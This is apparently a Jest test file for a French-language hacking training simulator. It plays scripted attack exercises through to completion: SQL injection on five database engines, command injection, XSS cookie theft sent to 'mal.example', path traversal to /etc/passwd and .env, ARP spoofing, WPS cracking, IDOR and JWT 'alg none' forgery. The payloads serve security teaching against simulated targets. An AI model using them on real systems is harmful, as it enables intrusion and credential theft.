import { exercises } from '@/data/exercises';
import type { TerminalEngine } from '@/lib/engines/types';
import { startSession, type Session } from '../../test-utils/engine';

function assertCleanOutput(s: Session, cmd: string) {
  const res = s.run(cmd);
  const text = res.lines.map((l) => l.text).join('\n');
  expect(res.lines.length).toBeGreaterThan(0);
  expect(text).not.toContain('undefined');
  return text;
}

type Step = { cmd: string; check?: (text: string, session: Session) => void };
const step = (x: Step | string): Step => (typeof x === 'string' ? { cmd: x } : x);

function play(engine: TerminalEngine, steps: (Step | string)[], expectSolved = true) {
  const s = startSession(engine);
  steps.map(step).forEach(({ cmd, check }) => {
    const text = assertCleanOutput(s, cmd);
    check?.(text, s);
  });
  if (expectSolved) expect(s.solved).toBe(true);
  return s;
}

const byId = (id: string) => exercises.find((e) => e.id === id)!.engine!;

describe('intégration — chaque exercice joué intégralement', () => {
  it('tous les exercices terminaux sont couverts par un scénario', () => {
    const terminal = exercises.filter((e) => e.kind === 'terminal');
    expect(terminal.length).toBeGreaterThanOrEqual(10);
    terminal.forEach((e) => expect(e.engine).toBeDefined());
  });

  it('ex-sqli — chaîne complète MySQL (bypass → probe → énumération → extraction)', () => {
    const s = play(byId('ex-sqli'), [
      {
        cmd: "login admin x' OR '1'='1' -- ",
        check: (t, session) => {
          expect(t).toContain('1 ligne');
          expect(session.goals.has('sqli-bypass')).toBe(true);
        },
      },
      {
        cmd: "dump x' order by 4 -- ",
        check: (t) => expect(t).toMatch(/4 colonnes|column/i),
      },
      {
        cmd: "dump x' union select null, null, null -- ",
        check: (t, session) => {
          expect(t).toContain('2 lignes');
          expect(session.goals.has('sqli-probe')).toBe(true);
        },
      },
      {
        cmd: "dump x' union select null, table_name, null from information_schema.tables where table_schema=database() -- ",
        check: (t, session) => {
          expect(t).toContain('information_schema');
          expect(t).toContain('customers');
          expect(session.goals.has('sqli-enum')).toBe(true);
        },
      },
      {
        cmd: "dump x' union select username, email, password from customers -- ",
        check: (t, session) => {
          expect(t).toContain('username');
          expect(session.goals.has('sqli-dump')).toBe(true);
        },
      },
    ]);
    expect(s.goals.size).toBe(4);
  });

  it('ex-sqli — le dump réussit sans passer par l’énumération (aucune étape bloquante)', () => {
    play(byId('ex-sqli'), [
      "login admin x' OR '1'='1' -- ",
      "dump x' union select null, null, null -- ",
      "dump x' union select username, email, password from customers -- ",
    ]);
  });

  it('ex-sqli — chaîne complète sur chaque SGBD alternatif', () => {
    const engine = byId('ex-sqli');
    const catalogues: Record<string, string> = {
      postgres: "dump x' union select null, table_name, null from information_schema.tables where table_schema='public' -- ",
      oracle: "dump x' union select null, table_name, null from all_tables where rownum <= 5 -- ",
      mssql: "dump x' union select null, name, null from sys.tables -- ",
      sqlite: "dump x' union select null, name, null from sqlite_master where type='table' -- ",
    };
    Object.keys(catalogues).forEach((db) => {
      play(engine, [
        `db ${db}`,
        "login admin x' OR '1'='1' -- ",
        "dump x' order by 4 -- ",
        "dump x' union select null, null, null -- ",
        catalogues[db],
        "dump x' union select username, email, password from customers -- ",
      ]);
    });
  });

  it('ex-cmdi — injection, whoami, lecture du flag (et ordre inversé)', () => {
    play(byId('ex-cmdi'), [
      { cmd: 'ping 8.8.8.8; whoami', check: (t) => expect(t).toContain('INJECTION') },
      { cmd: 'ping 8.8.8.8 && cat flag.txt', check: (t) => expect(t).toContain('FLAG') },
    ]);
    play(byId('ex-cmdi'), ['ping 8.8.8.8 | cat flag.txt', 'ping 8.8.8.8; whoami']);
  });

  it('ex-xss — alerte puis exfiltration du cookie (et exfiltration directe)', () => {
    play(byId('ex-xss'), [
      { cmd: 'search <img src=x onerror=alert(1)>', check: (t) => expect(t).toContain('alert') },
      {
        cmd: "search <img src=x onerror=fetch('https://mal.example/steal?c='+document.cookie)>",
        check: (t) => expect(t).toContain('EXFILTRATION'),
      },
    ]);
    play(byId('ex-xss'), ["search <script>fetch('https://mal.example/'+document.cookie)</script>"]);
  });

  it('ex-path — /etc/passwd puis .env (et ordre inversé)', () => {
    play(byId('ex-path'), [
      { cmd: 'view rapport_entretien_2024.pdf', check: (t) => expect(t).toContain('PDF') },
      { cmd: 'view ..%2f..%2f..%2f..%2fetc/passwd', check: (t) => expect(t).toContain('root:x:0:0') },
      { cmd: 'view ..%2f.env', check: (t) => expect(t).toContain('DB_PASS') },
    ]);
    play(byId('ex-path'), ['view ..%2f.env', 'view ..%2f..%2f..%2f..%2fetc/passwd']);
  });

  it('ex-hash — dictionnaire, 3 comptes faibles, résistance admin (et essais admin en premier)', () => {
    play(byId('ex-hash'), [
      { cmd: 'list', check: (t) => expect(t).toContain('sha256') },
      { cmd: 'crack 123456', check: (t) => expect(t).toContain('MATCH') },
      { cmd: 'crack motdepasse', check: () => undefined },
      { cmd: 'crack azerty2023', check: (t) => expect(t).toContain('3/3') },
      { cmd: 'crack PanthereNoir2025', check: () => undefined },
      { cmd: 'crack PanthereNeon9999', check: (t) => expect(t).toMatch(/MISSION|résiste|Comptes crackés/i) },
    ]);
    play(byId('ex-hash'), [
      'crack EssaiAdmin0001',
      'crack EssaiAdmin0002',
      'crack 123456',
      'crack motdepasse',
      'crack azerty2023',
    ]);
  });

  it('ex-sniff — arp, tcpdump prématuré (non bloquant), mitm, capture', () => {
    play(byId('ex-sniff'), [
      { cmd: 'arp -a', check: (t) => expect(t).toContain('10.0.0.15') },
      { cmd: 'tcpdump -A port 80', check: (t) => expect(t).toContain('arpspoof') },
      { cmd: 'arpspoof -t 10.0.0.15', check: (t) => expect(t).toContain('MITM ACTIF') },
      { cmd: 'tcpdump -A port 80', check: (t) => expect(t).toContain('pass=Printemps2024') },
    ]);
  });

  it('ex-wifi — scan, reaver sur WPS désactivé (non bloquant), pixie dust', () => {
    play(byId('ex-wifi'), [
      { cmd: 'airodump-ng wlan0', check: (t) => expect(t).toContain('BOX_Jardin_BT') },
      { cmd: 'reaver -i wlan0 -b B8:27:EB:44:7A:10', check: (t) => expect(t).toContain('désactivé') },
      { cmd: 'reaver -i wlan0 -b C0:3D:D9:8B:22:F4', check: (t) => expect(t).toContain('TruiteCassis33') },
    ]);
  });

  it('ex-idor — référence, commande étrangère, PII admin (et PII directe)', () => {
    play(byId('ex-idor'), [
      { cmd: 'whoami', check: (t) => expect(t).toContain('1023') },
      { cmd: 'curl /commandes/1023', check: (t) => expect(t).toContain('CX-1023') },
      { cmd: 'curl /commandes/1024', check: (t) => expect(t).toContain('j.robert') },
      { cmd: 'curl /utilisateurs/1024', check: (t) => expect(t).toContain('token_reinitialisation') },
    ]);
    play(byId('ex-idor'), ['curl /utilisateurs/1024', 'curl /commandes/1023', 'curl /commandes/1024']);
  });

  it('ex-jwt — décodage puis forge none (et forge direct)', () => {
    const token =
      'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1dGlsaXNhdGV1ciIsInJvbGUiOiJ1dGlsaXNhdGV1ciJ9.oLmRzWcE9Hh4A9q56kT1dM9dMlpzG98vYVmZdCqSjHw';
    play(byId('ex-jwt'), [
      { cmd: `decode ${token}`, check: (t) => expect(t).toContain('role') },
      { cmd: 'forge --alg none --role admin', check: (t) => expect(t).toContain('admin') },
    ]);
    play(byId('ex-jwt'), ['forge --alg none --role admin']);
  });

  it('ex-scan — arp-scan, nmap, nmap -sV sur le bon hôte (et -sV direct)', () => {
    play(byId('ex-scan'), [
      { cmd: 'arp-scan --localnet', check: (t) => expect(t).toContain('10.0.4.50') },
      { cmd: 'nmap 10.0.4.1', check: (t) => expect(t).toContain('-sV') },
      { cmd: 'nmap -sV 10.0.4.23', check: (t) => expect(t).toContain('JETREADY') },
      { cmd: 'nmap -sV 10.0.4.50', check: (t) => expect(t).toContain('vsftpd 2.3.4') },
    ]);
    play(byId('ex-scan'), ['nmap -sV 10.0.4.50']);
  });
});
